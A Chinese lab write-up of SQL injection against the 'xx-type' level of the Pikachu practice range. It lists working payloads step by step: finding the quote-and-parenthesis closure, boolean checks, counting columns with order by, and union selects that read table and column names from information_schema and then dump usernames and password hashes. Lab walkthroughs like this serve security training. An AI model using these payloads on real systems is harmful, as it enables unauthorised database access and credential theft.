---
title: Pikachu SQL 注入（xx 型）
date: 2026-12-06 00:35:00
tags:
  - Pikachu
  - SQL注入
  - xx型注入
  - union
categories:
  - 网络渗透
  - Pikachu实验
  - SQL注入
---

## 1. 找闭合方式

输入：

```
1'
```

{% asset_img 01.png %}
*图 1　输入单引号后报错，说明存在注入点*

让语法合法：

```
1')-- -
```

{% asset_img 02.png %}
*图 2　补上 `)` 和注释，页面恢复正常*

## 2. 确认能控制条件

```
1') or 1=1-- -
```

{% asset_img 03.png %}
*图 3　`or 1=1` 返回全部记录*

对照：

```
1') or 1=2-- -
```

{% asset_img 04.png %}
*图 4　`or 1=2` 条件不成立，没有记录*

## 3. 量列数

依次输入：

```
vince') order by 1-- -
```

{% asset_img 05.png %}
*图 5　order by 1*

```
vince') order by 2-- -
```

{% asset_img 06.png %}
*图 6　order by 2*

```
vince') order by 3-- -
```

{% asset_img 07.png %}
*图 7　order by 3 报错 Unknown column '3'*

有 2 列。

## 4. 找回显位

```
vince') union select 1,2-- -
```

{% asset_img 08.png %}
*图 8　回显位是 1 和 2*

## 5. 拿表名、列名

拿表名：

```
vince') union select 1,group_concat(table_name) from information_schema.tables where table_schema=database()-- -
```

{% asset_img 09.png %}
*图 9　当前库里的所有表名*

表名：`users`。

拿列名（`users` 的）：

```
vince') union select 1,group_concat(column_name) from information_schema.columns where table_name='users' and table_schema=database()-- -
```

{% asset_img 10.png %}
*图 10　users 表的列名*

## 6. 换出数据

```
vince') union select username,password from users-- -
```

{% asset_img 11.png %}
*图 11　直接取出用户名和密码哈希*

> 本文实验仅在自己的本地 Pikachu 靶场中进行。
